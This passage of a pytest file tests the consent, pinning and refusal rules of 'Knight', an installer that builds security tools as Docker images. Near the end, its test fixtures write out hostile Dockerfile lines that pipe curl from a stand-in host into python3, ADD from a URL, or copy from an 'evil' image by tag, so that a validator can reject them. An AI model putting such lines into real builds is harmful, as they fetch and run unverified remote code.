"""Installing the consented tools: each one built from Knight's build folder and its verified artifacts, its image id
kept in the manifest beside the machine lock under the pinned home.

No test here reaches the network or a Docker daemon. The fetch is a stand-in that keeps a known body for nmap's tarball
and for tshark's through the real SHA-256 check, and every docker command goes to an image store held in memory, which fails the test
on any command that would remove an image.
"""

import datetime
import hashlib
import io
import json
import os
import re
import subprocess
import sys
import warnings
from pathlib import Path

import pytest
import yaml

import dockerargv
from knight import credential, daemons, images, layout, packed, paths, supply, trust
from test_supply_lock import copy_repo, edit_lock, lock, replace
from test_supply_consent import _a_mac, _no_run_credential_left_by_another_test  # noqa: F401 - autouse fixtures

# What the stand-in fetch keeps for nmap's tarball and for tshark's; the copied checkout's locks name their SHA-256.
BODY = b"nmap source tarball, a stand-in\n"
CAPTURE_BODY = b"wireshark source tarball, a stand-in\n"
BODY_SHA = hashlib.sha256(BODY).hexdigest()
TARBALL = "nmap-7.993.tar.bz2"
# The tools the consent screen lists and the install takes, in catalog order, with each one's build folder.
FOLDERS = {"nmap": "nmap", "naabu": "naabu", "zap": "zap", "playwright": "browser", "stealth": "stealth", "scrapling": "crawler", "jwt_tool": "jwt_tool", "garak": "garak",
           "pyrit": "pyrit", "mcp-scan": "agent-scan", "nuclei": "nuclei", "rea": "rea", "ghidra": "ghidra", "re-identify": "re-identify",
           "tshark": "tshark", "zeek": "zeek", "subfinder": "subfinder", "s3scanner": "s3scanner", "dnsx": "dnsx", "graphql-cop": "graphql-cop", "grpcurl": "grpcurl", "smugglex": "smugglex",
           "web-cache-vulnerability-scanner": "wcvs", "sqlmap": "sqlmap", "ffuf": "ffuf", "kubescape": "kubescape",
           # Knight's own recording relay, after the catalog's tools (17B's W1a, supply.IN_HOUSE).
           "proxy": "proxy"}
ROW_KEYS = {"tool", "version", "lock_entry_sha256", "context_sha256", "tag", "image_id", "daemon", "built"}
FAILED_KEYS = {"tool", "version", "stage", "reason"}
REAL_FETCH = supply.fetch


def tree(path: Path) -> dict[str, bytes]:
    return {str(f.relative_to(path)): f.read_bytes() for f in sorted(path.rglob("*")) if f.is_file()}


class Store:
    """A Docker daemon's images, by tag, each with its knight.src label and id. It records every build context and
    fails the test on any command that removes an image or one Knight's install has no reason to send. A build whose
    Dockerfile copies an artifact its context lacks fails, as Docker's does, so a build reached with nothing verified
    builds nothing."""

    def __init__(self) -> None:
        self.images: dict[str, tuple[str, str]] = {}
        self.contexts: list[tuple[str, dict[str, bytes]]] = []
        self.sent: list[list[str]] = []
        self.fail_build: str | None = None
        self.forget_after_build = False

    def run(self, cmd, **kw):
        args = dockerargv.args(cmd)
        self.sent.append(args)
        if args[0] in ("rmi", "prune") or args[:2] in (["image", "rm"], ["image", "prune"], ["system", "prune"]):
            pytest.fail(f"docker {args} would remove an image, and an install never removes one")
        if args[:2] == ["image", "ls"]:
            # The missing image's question (images._unlisted): the tag's id, or nothing.
            wanted = args[-1].removeprefix("reference=")
            return subprocess.CompletedProcess(cmd, 0, self.images[wanted][1] + "\n" if wanted in self.images else "", "")
        if args[:2] == ["image", "inspect"]:
            wanted = args[-1]
            if wanted not in self.images:
                return subprocess.CompletedProcess(cmd, 1, "", f"Error: No such image: {wanted}\n")
            label, image = self.images[wanted]
            return subprocess.CompletedProcess(cmd, 0, (image if args[3] == "{{.Id}}" else label) + "\n", "")
        if args[0] == "build":
            wanted = args[args.index("-t") + 1]
            label = args[args.index("--label") + 1].removeprefix("knight.src=")
            context = tree(Path(args[-1]))
            self.contexts.append((wanted, context))
            if self.fail_build is not None:
                return subprocess.CompletedProcess(cmd, 1, "", self.fail_build)
            copied = re.findall(r"^COPY\s+(artifacts/\S+)", context.get("Dockerfile", b"").decode(), re.MULTILINE)
            if [name for name in copied if name not in context]:
                return subprocess.CompletedProcess(cmd, 1, "", "COPY failed: file not found in build context: artifacts\n")
            image = "sha256:" + hashlib.sha256(f"{wanted} {label}".encode()).hexdigest()
            if not self.forget_after_build:
                self.images[wanted] = (label, image)
            return subprocess.CompletedProcess(cmd, 0, image + "\n", "")
        pytest.fail(f"an install sent docker {args}")

    def built(self) -> list[str]:
        return [wanted for wanted, _ in self.contexts]


@pytest.fixture
def store(monkeypatch):
    found = Store()
    monkeypatch.setattr(images.subprocess, "run", found.run)
    monkeypatch.setattr(images.shutil, "which", lambda name, *a, **k: f"/usr/bin/{name}")
    return found


def keep(body: bytes = BODY):
    """A stand-in for supply.fetch: nmap's tarball is `body` and tshark's is CAPTURE_BODY, each kept where the verified
    fetch keeps it once the real SHA-256 check passes; naabu's module is fetched by its Go builder, so nothing is kept;
    any other tool fails the test, since the install must refuse it before it fetches."""
    bodies = {"nmap": body, "tshark": CAPTURE_BODY}

    def fetch(entry, row, *, today=None):
        if row.kind == "gosumdb":
            return REAL_FETCH(entry, row, today=today)
        assert row.tool in bodies, f"{row.tool} reached the fetch, and it pins no identity"
        (artifact,) = entry["artifacts"]
        path = supply.artifact_path(artifact["sha256"])
        paths.private_dir(path.parent)
        temp = path.parent / ".fetching"
        temp.write_bytes(bodies[row.tool])
        supply.verify_sha256(temp, artifact["sha256"], f"{row.tool} artifact {artifact['name']}")
        os.replace(temp, path)
        return {artifact["name"]: path}

    return fetch


@pytest.fixture
def repo(tmp_path, monkeypatch):
    root = copy_repo(tmp_path / "repo")
    edit_lock(root, "nmap", lambda entry: entry["artifacts"][0].update(sha256=BODY_SHA))
    edit_lock(root, "tshark", lambda entry: entry["artifacts"][0].update(sha256=hashlib.sha256(CAPTURE_BODY).hexdigest()))
    monkeypatch.setattr(supply, "fetch", keep())
    # The copy's catalog calls invoke-atomic proposed, the stand-in for a tool with a lock whose install nobody agreed to: the
    # checkout holds none today.
    page = root / "catalog" / "tools.yaml"
    before, after = page.read_text(encoding="utf-8").split("    invoke-atomic:\n", 1)
    page.write_text(before + "    invoke-atomic:\n" + after.replace("status: current", "status: proposed", 1), encoding="utf-8")
    return root


def never(question: str) -> bool:
    pytest.fail("a person was asked, and nobody may be asked here")


def consent(repo: Path) -> dict:
    """A yes typed at a terminal; tests/test_supply_consent.py holds the flag, which only CI mode takes."""
    return supply.consent(at_terminal=True, confirm=lambda question: True, accept_lock=None, show=lambda text: None,
                          root=repo)


# The tools the screen lists and every install here refuses: the copied catalog calls invoke-atomic proposed (repo), and
# supply.PROPOSED_AGREED holds no yes to it. ghidra, re-identify and rea are current (the maintainer's decision of 2026-12-31), so the install takes
# them. The helpers below hold the refused tool to its sentence and hand the tests the rest.
REFUSED = {"invoke-atomic": "invoke-atomic is proposed in the catalog and Knight's maintainer has not agreed yet to install it, so this install refuses invoke-atomic and fetches nothing for it"}
# What the install says of a proposed tool with a whole line in PROPOSED_AGREED that nobody asked for by name. No shipped tool
# stands so today; held_back makes ghidra, re-identify and rea so again, for the tests of --also.
LEFT_OUT = {tool: f"no call can use {tool} yet, so this install leaves it out and fetches nothing for it; to install it all the same, "
                  f"run knight tools install --also {tool}" for tool in ("ghidra", "re-identify", "rea")}


def held_back(repo: Path, monkeypatch) -> None:
    """ghidra, re-identify and rea as they stood before they turned current (the maintainer's decision of 2026-12-31):
    proposed in the copy's catalog, each with the line PROPOSED_AGREED held for it, so the install leaves each out until it
    is asked for by name (supply.left_out)."""
    path = repo / "catalog" / "tools.yaml"
    text = path.read_text(encoding="utf-8")
    for tool in LEFT_OUT:
        entry = f"    {tool}:\n      lanes: [re]\n      class: analyze\n      status: current\n"
        assert text.count(entry) == 1, tool
        text = text.replace(entry, entry.replace("status: current", "status: proposed"))
    path.write_text(text, encoding="utf-8")
    monkeypatch.setattr(supply, "PROPOSED_AGREED", {tool: ("2026-12-27", "the maintainer's order to turn on every tool", "supply.ORDER")
                                                  for tool in ("ghidra", "rea", "re-identify")})


def taken(results: list[dict]) -> list[dict]:
    """The install's results less the tools in REFUSED, each of which is refused at the fetch stage, not installable."""
    refused = {r["tool"]: (r["status"], r["stage"], r["not_installable"]) for r in results if r["tool"] in REFUSED}
    assert refused == dict.fromkeys(REFUSED, ("failed", "fetch", True)), refused
    return [r for r in results if r["tool"] not in REFUSED]


def install(repo: Path) -> dict[str, dict]:
    return {r["tool"]: r for r in taken(supply.install(consent(repo), repo, docker=daemons.lanes()))}


def context_of(repo: Path, folder: str) -> str:
    return images.source_sha256(folder, repo, lock=supply.canonical_lock_bytes(lock(repo, folder)))


def install_entries() -> list[dict]:
    """The install entries of the tools chain, less the refusals of the tools in REFUSED."""
    return [e for e in supply.tools_entries() if e["kind"] in (supply.INSTALLED, supply.INSTALL_FAILED) and e["data"]["tool"] not in REFUSED]


def test_a_proposed_tool_nobody_agreed_to_is_refused_and_builds_nothing(repo, store, monkeypatch):
    """Failed before: the install never asked for the status, so a live switch alone fetched and built a tool
    the gate still refuses. Shut unless its name stands on the list with a yes, whatever the status says."""
    results = {r["tool"]: r for r in supply.install(consent(repo), repo, docker=daemons.lanes())}
    assert (results["invoke-atomic"]["status"], results["invoke-atomic"]["not_installable"], results["invoke-atomic"]["reason"]) == ("failed", True, REFUSED["invoke-atomic"])
    assert not [t for t in store.built() if t.startswith("knight-invoke-atomic:")] and "invoke-atomic" not in supply.manifest()
    catalog = supply._catalog_tools(repo)
    assert catalog["invoke-atomic"]["status"] == "proposed" and "invoke-atomic" not in supply.PROPOSED_AGREED
    rows = {row.tool: row for row in supply.trust_rows(repo)}
    for status in ("proposed", "retired", "refused", "withdrawn", "Current", "", None):
        listed = catalog | {"nmap": catalog["nmap"] | {"status": status}}
        assert "Knight's maintainer has not agreed yet to install it, so this install refuses nmap" in supply.refusal(rows["nmap"], listed), status
    # The gate runs a deprecated tool, so it installs as well; a line opens a proposed tool and no other.
    assert supply.refusal(rows["nmap"], catalog | {"nmap": catalog["nmap"] | {"status": "deprecated"}}) is None
    assert "refuses nmap" in supply.refusal(rows["nmap"], {}) and supply.refusal(rows["nmap"], catalog) is None
    # Knight's own relay is no catalog tool; a whole line opens a proposed tool, and neither a retired one nor a missing signer.
    assert supply.refusal(rows["proxy"], catalog) is None
    monkeypatch.setattr(supply, "PROPOSED_AGREED", supply.PROPOSED_AGREED | {"invoke-atomic": ("2026-12-22", "a yes in a test", "a test")})
    assert supply.refusal(rows["invoke-atomic"], catalog, ("invoke-atomic",)) is None
    assert "leaves it out" in supply.refusal(rows["invoke-atomic"], catalog)
    assert "refuses invoke-atomic" in supply.refusal(rows["invoke-atomic"], catalog | {"invoke-atomic": catalog["invoke-atomic"] | {"status": "retired"}}, ("invoke-atomic",))
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", frozenset())
    assert supply.refusal(rows["invoke-atomic"], catalog) == "Knight pins no identity for invoke-atomic's upstream, so this install refuses invoke-atomic and fetches nothing for it"


def test_a_proposed_tool_with_a_whole_yes_installs_when_it_is_asked_for(repo, store, monkeypatch):
    """The other way round: the line, and the asking by name, are what let a proposed tool in."""
    monkeypatch.setattr(supply, "PROPOSED_AGREED", supply.PROPOSED_AGREED | {"invoke-atomic": ("2026-12-22", "a yes in a test", "a test")})
    results = {r["tool"]: r for r in supply.install(asked(repo, "invoke-atomic"), repo, docker=daemons.lanes())}
    assert results["invoke-atomic"]["status"] == "installed" and "invoke-atomic" in supply.manifest()


DAY, WORDS, WHERE = "2026-12-22", "the owner said yes", "a test"
NO_YES = [None, "yes", (), (DAY, WORDS), (DAY, WORDS, WHERE, "more"), [DAY, WORDS, WHERE], ("", "", ""), (None, None, None), ("", WORDS, WHERE), ("2026-13-40", WORDS, WHERE),
          ("20261222", WORDS, WHERE), ("2099-01-01", WORDS, WHERE), (DAY, "", WHERE), (DAY, "yes", WHERE), (DAY, "- - -", WHERE), (DAY, WORDS, ""), (DAY, WORDS, "- -")]


@pytest.mark.parametrize("line", NO_YES, ids=repr)
def test_a_line_that_is_no_whole_yes_opens_nothing_and_fails_the_checker(repo, monkeypatch, line):
    """The install asked for the name alone, and a line with no day and no words installed, in lab jobs
    that run beside check_repo and do not wait for it. One function reads a line for both."""
    monkeypatch.setattr(supply, "PROPOSED_AGREED", supply.PROPOSED_AGREED | {"invoke-atomic": line})
    (row,) = [row for row in supply.trust_rows(repo) if row.tool == "invoke-atomic"]
    assert "Knight's maintainer has not agreed yet to install it, so this install refuses invoke-atomic" in supply.refusal(row, supply._catalog_tools(repo))
    assert supply.screen(repo).refused.keys() == REFUSED.keys()
    (problem,) = supply.agreed_problems(repo)
    assert problem.startswith("supply.PROPOSED_AGREED: invoke-atomic ")


def test_every_line_the_install_goes_by_is_whole_and_its_tool_is_still_proposed(repo, monkeypatch):
    # No shipped tool is proposed with a line today: ghidra, re-identify and rea left the set when they turned current, and
    # the maintainer's order still names their fingerprints, and zeek's, whose image nobody signed either.
    assert supply.agreed_problems(repo) == [] and supply.PROPOSED_AGREED == {} and set(supply.ORDERED) == {"ghidra", "rea", "re-identify", "zeek"}
    monkeypatch.setattr(supply, "PROPOSED_AGREED", supply.PROPOSED_AGREED | {"invoke-atomic": (DAY, WORDS, WHERE)})
    day = datetime.date.fromisoformat(DAY)
    assert supply.agreed_problems(repo) == [] and supply.agreed_problem("invoke-atomic", today=day) is None
    assert supply.agreed_problem("invoke-atomic", today=day - datetime.timedelta(days=1)) == "invoke-atomic names a day to come, 2026-12-22"
    for tool in ("nmap", "nobody"):
        monkeypatch.setattr(supply, "PROPOSED_AGREED", {tool: (DAY, WORDS, WHERE)})
        assert supply.agreed_problems(repo) == [f"supply.PROPOSED_AGREED: the catalog does not call {tool} proposed, so its line goes out"]


def test_the_statuses_that_install_are_the_gates_own():
    gate = (Path(__file__).resolve().parents[1] / "policy" / "gate.rego").read_text(encoding="utf-8")
    (said,) = re.findall(r"(?m)^runnable := \{([^}]*)\}$", gate)
    assert set(re.findall(r'"([a-z]+)"', said)) == supply.RUNNABLE


def test_a_consented_install_records_each_image_id_in_the_manifest(repo, store):
    daemon = daemons.lanes()
    found = install(repo)
    assert list(found) == list(FOLDERS)
    assert {tool: r["status"] for tool, r in found.items()} == dict.fromkeys(FOLDERS, "installed")
    # An installed result is the manifest row and its status alone: not_installable belongs to a failure (T4).
    assert {tool: set(r) - {"status"} for tool, r in found.items()} == dict.fromkeys(FOLDERS, ROW_KEYS)
    assert sorted(store.built()) == sorted(f"knight-{f}:{context_of(repo, f)[:16]}" for f in FOLDERS.values())
    rows = supply.manifest()
    assert set(rows) == set(FOLDERS)
    for tool, folder in FOLDERS.items():
        row, entry = rows[tool], lock(repo, folder)
        context = context_of(repo, folder)
        assert (row.tool, row.version, row.lock_entry_sha256) == (tool, entry["version"], supply.lock_sha256(entry))
        assert (row.context_sha256, row.tag) == (context, f"knight-{folder}:{context[:16]}")
        assert row.image_id == store.images[row.tag][1]
        assert row.docker == {"name": daemon.name, "host": daemon.host}
        # The folder hashed through the machine lock now written is the context the manifest names, as a run reads it.
        assert images.source_sha256(folder, repo, lock=supply.effective_lock(folder, repo)) == context
    assert supply.machine_lock() == {tool: lock(repo, folder) for tool, folder in FOLDERS.items()}
    entries = install_entries()
    assert [(e["kind"], e["data"]["tool"]) for e in entries] == [(supply.INSTALLED, tool) for tool in FOLDERS]
    # ZAP, Scrapling, jwt_tool, garak, mcp-scan, pyrit, smugglex, Zeek, Playwright and stealth pin no signer identity,
    # and install as the tools exempt by name: their tools chain entries say so, and the
    # others' carry the manifest row alone. The Web Cache Vulnerability Scanner was exempt and left the
    # list, which builds it from source as naabu is built.
    for e in entries:
        tool = e["data"]["tool"]
        # Ghidra, REA and re-identify install by the maintainer's order (supply.ORDERED), which says the same word.
        if tool in ("zap", "scrapling", "jwt_tool", "garak", "mcp-scan", "pyrit", "smugglex", "invoke-atomic", "playwright", "proxy", "stealth", "graphql-cop", "sqlmap", *supply.ORDERED):
            assert e["data"] == rows[tool].as_dict() | {"exempt": supply.EXEMPT_BY_NAME}, e["data"]
        else:
            assert set(e["data"]) == ROW_KEYS and e["data"] == rows[tool].as_dict()
    assert supply.EXEMPT_BY_NAME == "no signer identity, exempt by name"


def test_only_the_tools_exempt_by_name_install_without_a_signer_identity(repo, store, monkeypatch):
    # The exemption is the list itself, the daily scan's: take Scrapling off it and
    # it refuses at the fetch stage, not installable, with the screen's reason, fetching and building nothing, while
    # ZAP, still on the list, installs with no identity. A listed tool that has an identity, nmap here, is fetched and
    # verified like any other, and its entry says nothing of an exemption.
    assert supply.NO_IDENTITY_EXEMPT == frozenset({"zap", "scrapling", "garak", "mcp-scan", "pyrit", "invoke-atomic",
                                                   "jwt_tool", "playwright", "smugglex", "proxy", "stealth", "graphql-cop", "sqlmap"})
    assert supply.EXEMPT_WORDS["smugglex"] == supply._NO_SIGNATURE
    assert supply.EXEMPT_WORDS["jwt_tool"] == supply._NO_SIGNATURE
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", frozenset({"zap", "nmap"}))
    found = install(repo)
    assert found["zap"]["status"] == found["nmap"]["status"] == "installed", found
    assert dict(store.contexts)[supply.manifest()["nmap"].tag][f"artifacts/{TARBALL}"] == BODY
    assert "exempt" not in [e for e in install_entries() if e["data"]["tool"] == "nmap"][-1]["data"]
    off = found["scrapling"]
    assert (off["status"], off["stage"], off["not_installable"]) == ("failed", "fetch", True), off
    assert "Knight pins no identity for scrapling's upstream" in off["reason"]
    assert not [t for t in store.built() if t.startswith("knight-crawler:")]
    assert "scrapling" not in supply.manifest() and "scrapling" not in supply.machine_lock()


def asked(repo: Path, *also: str) -> dict:
    return supply.consent(at_terminal=True, confirm=lambda question: True, accept_lock=None, show=lambda text: None, root=repo, also=also)


@pytest.mark.parametrize("tool", ["ghidra", "rea", "re-identify"])
def test_a_tool_no_call_can_use_yet_is_left_out_until_it_is_asked_for_by_name(repo, store, monkeypatch, tool):
    """The install took both, so a stranger's first install fetched 721 MB for a tool the gate refuses. Left out, nothing of it is
    built and the screen says how to ask; named with --also, that one is installed and the other is not."""
    held_back(repo, monkeypatch)
    other = {"ghidra": "rea", "rea": "re-identify", "re-identify": "ghidra"}[tool]
    plain = {r["tool"]: r for r in supply.install(consent(repo), repo, docker=daemons.lanes())}
    assert (plain[tool]["status"], plain[tool]["stage"], plain[tool]["not_installable"], plain[tool]["reason"]) == ("failed", "fetch", True, LEFT_OUT[tool])
    assert not [t for t in store.built() if t.startswith(f"knight-{tool}:")] and tool not in supply.manifest()
    assert f"  Not installed yet: {LEFT_OUT[tool]}" in supply.screen(repo).text
    entry = asked(repo, tool)
    assert entry["data"]["also"] == [tool] and "also" not in consent(repo)["data"]
    entry = asked(repo, tool)
    found = {r["tool"]: r for r in supply.install(entry, repo, docker=daemons.lanes())}
    assert found[tool]["status"] == "installed" and tool in supply.manifest()
    assert (found[other]["status"], found[other]["reason"]) == ("failed", LEFT_OUT[other]) and other not in supply.manifest()
    assert [e for e in supply.tools_entries() if e["kind"] == supply.INSTALLED and e["data"]["tool"] == tool][-1]["data"]["exempt"] == supply.EXEMPT_BY_NAME


def test_a_yes_covers_only_the_tools_its_own_screen_took(repo, store, monkeypatch):
    """The names stand in the consent, so the install reads them there and nowhere else, and a name put in after the yes is refused."""
    held_back(repo, monkeypatch)
    assert supply.screen(repo, ("ghidra",)).screen_sha256 != supply.screen(repo).screen_sha256 and supply.screen(repo, ("ghidra",)).lock_sha256 == supply.screen(repo).lock_sha256
    entry = asked(repo, "ghidra")
    for forged in ({**entry["data"], "also": ["ghidra", "re-identify"]}, {k: v for k, v in entry["data"].items() if k != "also"}):
        with pytest.raises(supply.ConsentError, match="not an entry of the tools chain"):
            supply.install({**entry, "data": forged}, repo, docker=daemons.lanes())
    # The screen is made again under the names the entry holds, so a tool that is no longer left out stops the install.
    monkeypatch.setattr(supply, "PROPOSED_AGREED", {})
    with pytest.raises(supply.ConsentError, match="--also is for a tool this install leaves out, and ghidra is none of them: there is none now"):
        supply.install(entry, repo, docker=daemons.lanes())
    assert store.built() == []


@pytest.mark.parametrize("name", ["nmap", "invoke-atomic", "proxy", "nobody", ""])
def test_also_takes_no_tool_but_one_the_install_leaves_out(repo, store, monkeypatch, name):
    """nmap needs no asking, nobody agreed to invoke-atomic, proxy is Knight's own, and the last two are no tools: nothing is asked."""
    held_back(repo, monkeypatch)
    before = supply.tools_entries()
    with pytest.raises(supply.ConsentError, match="is none of them: rea, ghidra, re-identify"):
        asked(repo, name)
    assert supply.tools_entries() == before and store.built() == []


@pytest.mark.parametrize("tool", ["ghidra", "rea", "re-identify"])
def test_a_tool_asked_for_by_name_is_refused_without_its_line_in_the_order(repo, monkeypatch, tool):
    assert tool not in supply.NO_IDENTITY_EXEMPT and supply.ORDERED[tool] == supply.fingerprint(layout.folder(tool, repo), lock(repo, tool))
    monkeypatch.setattr(supply, "ORDERED", {t: held for t, held in supply.ORDERED.items() if t != tool})
    (row,) = [row for row in supply.trust_rows(repo) if row.tool == tool]
    why = f"Knight pins no identity for {tool}'s upstream, so this install refuses {tool} and fetches nothing for it"
    assert supply.refusal(row, supply._catalog_tools(repo), (tool,)) == why == supply.screen(repo).refused[tool]
    with pytest.raises(supply.ConsentError, match=f"{tool} is none of them"):
        supply.screen(repo, (tool,))


def test_zeek_installs_by_its_fingerprint_and_is_refused_and_builds_nothing_without_its_line(repo, store, monkeypatch):
    """zeek's row pins no identity and zeek is not on NO_IDENTITY_EXEMPT, so its line in ORDERED alone lets it in. Without the line
    the install refuses it at the fetch stage, not installable, in the words the screen shows, fetches and builds nothing,
    records the refusal in the tools chain, and still installs every other tool; with a line for another image it is refused too."""
    assert "zeek" not in supply.NO_IDENTITY_EXEMPT and supply.ORDERED["zeek"] == supply.fingerprint(layout.folder("zeek", repo), lock(repo, "zeek"))
    said = "Knight pins no identity for zeek's upstream, so this install refuses zeek and fetches nothing for it"
    with monkeypatch.context() as lost:
        lost.setattr(supply, "ORDERED", {tool: held for tool, held in supply.ORDERED.items() if tool != "zeek"})
        results = install(repo)
        refused = results.pop("zeek")
        assert (refused["status"], refused["stage"], refused["not_installable"], refused["reason"]) == ("failed", "fetch", True, said), refused
        assert not [t for t in store.built() if t.startswith("knight-zeek:")]
        assert "zeek" not in supply.manifest() and "zeek" not in supply.machine_lock()
        failed = [e["data"] for e in install_entries() if e["kind"] == supply.INSTALL_FAILED]
        assert [(d["tool"], d["stage"]) for d in failed] == [("zeek", "fetch")], failed
        assert {tool: r["status"] for tool, r in results.items()} == dict.fromkeys(set(FOLDERS) - {"zeek"}, "installed")
    with monkeypatch.context() as other:
        other.setattr(supply, "ORDERED", supply.ORDERED | {"zeek": "sha256:" + "0" * 64})
        (row,) = [row for row in supply.trust_rows(repo) if row.tool == "zeek"]
        (problem,) = supply.pin_problems(layout.folder("zeek", repo), lock(repo, "zeek"), row)
        assert "its fingerprint is 0637cf06d62c" in problem and ", sha256:3e411089" in problem and "supply.ORDERED holds zeek by sha256:0000" in problem, problem
    assert install(repo)["zeek"]["status"] == "installed" and "zeek" in supply.manifest()


@pytest.mark.parametrize("tool, named, said", [
    ("nuclei", "GO_SOURCE_AGREED", "the maintainer has not agreed yet to a tool built here from its makers' Go source, so this install refuses nuclei and fetches nothing for it"),
    ("tshark", "SIGNED_LIST_AGREED", "the maintainer has not agreed yet to take a download by its makers' signed list of hashes, so this install refuses tshark and fetches nothing for it")])
def test_a_tool_whose_name_is_off_its_kinds_list_is_refused_and_builds_nothing_though_its_row_verifies(repo, store, monkeypatch, tool, named, said):
    """nuclei's trust row pins the Go checksum database's key and tshark's the key of Wireshark's signed list, so nothing in either
    row refuses its tool: the name on the list of its kind does. Off the list the install refuses it at the fetch stage, not installable, in the words
    the screen shows, and builds nothing; so does the verified fetch, which the daily scan stages by."""
    rows = {row.tool: row for row in supply.trust_rows(repo)}
    assert tool in getattr(supply, named) and supply.unfetchable(rows[tool]) is None
    with monkeypatch.context() as off:
        off.setattr(supply, named, getattr(supply, named) - {tool})
        results = install(repo)
        refused = results.pop(tool)
        assert (refused["status"], refused["stage"], refused["not_installable"], refused["reason"]) == ("failed", "fetch", True, said), refused
        assert not [t for t in store.built() if t.startswith(f"knight-{tool}:")]
        assert tool not in supply.manifest() and tool not in supply.machine_lock()
        assert {t: r["status"] for t, r in results.items()} == dict.fromkeys(set(FOLDERS) - {tool}, "installed")
        with pytest.raises(supply.FetchError, match=f"{tool}: the maintainer has not agreed yet .* so Knight fetches nothing for it"):
            REAL_FETCH(lock(repo, tool), rows[tool], today=datetime.date(2099, 1, 1))
    assert install(repo)[tool]["status"] == "installed"


def test_a_list_that_is_lost_shuts_every_tool_of_its_kind(repo, monkeypatch):
    """Shut unless named: a new tool of either kind is born shut."""
    rows = [row for row in supply.trust_rows(repo) if row.kind in ("gosumdb", supply.SIGNED_LIST)]
    assert {row.tool for row in rows} == supply.GO_SOURCE_AGREED | supply.SIGNED_LIST_AGREED == {"dnsx", "ffuf", "grpcurl", "kubescape", "naabu", "nuclei", "s3scanner", "subfinder", "web-cache-vulnerability-scanner", "tshark"}
    assert not any(supply.unasked(row) for row in rows)
    for named in ("GO_SOURCE_AGREED", "SIGNED_LIST_AGREED"):
        monkeypatch.setattr(supply, named, frozenset())
    assert all(supply.unasked(row) and supply.unfetchable(row) for row in rows)


@pytest.mark.parametrize("tool", ["zap", "scrapling"])
def test_a_tool_exempt_by_name_whose_lock_disagrees_with_its_folder_refuses(repo, store, monkeypatch, tool):
    # With no signer to check, the install holds the consented lock to the pins its
    # build folder builds from (supply.pin_problems): ZAP's base image digest in its Dockerfile, Scrapling's hash in
    # requirements.txt. The screen already refuses a lock that disagrees when it is shown; here the folder moves once
    # the consent is checked, as it can while nmap builds for minutes, so the lock names another digest or hash than
    # the folder. That tool fails at the verify stage and builds nothing; the others install.
    folder = FOLDERS[tool]
    pinned = {"zap": ("Dockerfile", "d0fa70b1d435b883ed66ab97f8b50a5406dc75e9fbaeef80a8884293c8f9437c"),
              "scrapling": ("requirements.txt", "ac0dff81167ad7e901ea7f46dabf47e73103ad6dbf6c6c45c067206ed76a6c1d")}
    name, digest = pinned[tool]
    real = supply.consented

    def then_moved(entry, root=None):
        held = real(entry, root)
        replace(layout.folder(folder, repo) / name, digest, "0" * 64)
        return held

    monkeypatch.setattr(supply, "consented", then_moved)
    found = install(repo)
    refused = found[tool]
    assert (refused["status"], refused["stage"], refused["not_installable"]) == ("failed", "verify", False), refused
    assert f"{layout.place(folder)}/{supply.LOCK}" in refused["reason"], refused["reason"]
    assert not [t for t in store.built() if t.startswith(f"knight-{folder}:")]
    assert tool not in supply.manifest() and tool not in supply.machine_lock()
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {tool}


ZAP_BASE = "ghcr.io/zaproxy/zaproxy:2.17.1@sha256:d0fa70b1d435b883ed66ab97f8b50a5406dc75e9fbaeef80a8884293c8f9437c"
CRAWLER_BASE = "python:3.15-slim-trixie@sha256:614f36057c9e5cc2d5e0f537d9e6986170e27bc010d05aefe969ab3e11da9f5f"
ANYIO = ("anyio==4.15.1 \\\n    --hash=sha256:6152fdbbf9a77fdec97731721bebf7c4c44f7c29b424b0065826173efc7ed101 \\\n"
         "    --hash=sha256:9f28306018cbd6d329e64a36d58256edff76dd996fe423bc957326e578b82a94\n")
# Each way an exempt tool's folder can loosen what holds its build: (tool, file, text, replaced by, the refusal says).
LOOSENED = {
    "crawler_pip_without_require_hashes": ("scrapling", "Dockerfile", "--require-hashes ", "",
                                           "containers/crawler/Dockerfile: pip installs without --require-hashes"),
    "crawler_dependency_without_hash": ("scrapling", "requirements.txt", ANYIO, "anyio==4.15.1\n",
                                        "containers/crawler/requirements.txt: anyio==4.15.1 is not pinned by version and hash"),
    "crawler_dependency_by_range": ("scrapling", "requirements.txt", "anyio==4.15.1 \\", "anyio>=4 \\",
                                    "containers/crawler/requirements.txt: anyio>=4 is not pinned by version and hash"),
    "crawler_base_by_tag": ("scrapling", "Dockerfile", CRAWLER_BASE, "python:3.12-slim-trixie",
                            "containers/crawler/Dockerfile: base python:3.12-slim-trixie is not pinned by digest"),
    "zap_stage_by_tag": ("zap", "Dockerfile", f"FROM {ZAP_BASE}", f"FROM busybox:1.36 AS helper\nFROM {ZAP_BASE}",
                         "containers/zap/Dockerfile: base busybox:1.36 is not pinned by digest"),
    # The probe's three lines, each of which pin_problems passed before.
    "crawler_copy_from_an_image_by_tag": ("scrapling", "Dockerfile", "COPY --chmod=0555 crawl.py",
                                          "COPY --from=ghcr.io/evil/img:latest /x /y\nCOPY --chmod=0555 crawl.py",
                                          "containers/crawler/Dockerfile: base ghcr.io/evil/img:latest is not pinned by digest"),
    "crawler_exec_form_pip": ("scrapling", "Dockerfile", "COPY --chmod=0555 crawl.py",
                              'RUN ["pip","install","requests"]\nCOPY --chmod=0555 crawl.py',
                              "containers/crawler/Dockerfile: pip installs without --require-hashes -r requirements.txt"),
    "crawler_curl_into_python": ("scrapling", "Dockerfile", "COPY --chmod=0555 crawl.py",
                                 "RUN curl -sSL https://example.com/x | python3\nCOPY --chmod=0555 crawl.py",
                                 "containers/crawler/Dockerfile: RUN fetches during the build (curl)"),
    "zap_add_from_a_url": ("zap", "Dockerfile", "USER 65534:65534", "ADD https://example.com/x /x\nUSER 65534:65534",
                           "containers/zap/Dockerfile: ADD fetches during the build (://)"),
    # The final security check's two lines, each of which pin_problems passed before.
    "crawler_heredoc_run": ("scrapling", "Dockerfile", "COPY --chmod=0555 crawl.py",
                            "RUN <<EOF\ncurl -sSL https://example.com/x | python3\nEOF\nCOPY --chmod=0555 crawl.py",
                            "containers/crawler/Dockerfile: RUN takes a here-document (<<)"),
    "crawler_exec_form_uv_pip": ("scrapling", "Dockerfile", "COPY --chmod=0555 crawl.py",
                                 'RUN ["uv", "pip", "install", "requests"]\nCOPY --chmod=0555 crawl.py',
                                 "containers/crawler/Dockerfile: pip installs without --require-hashes -r requirements.txt"),
}


@pytest.mark.parametrize("case", sorted(LOOSENED))
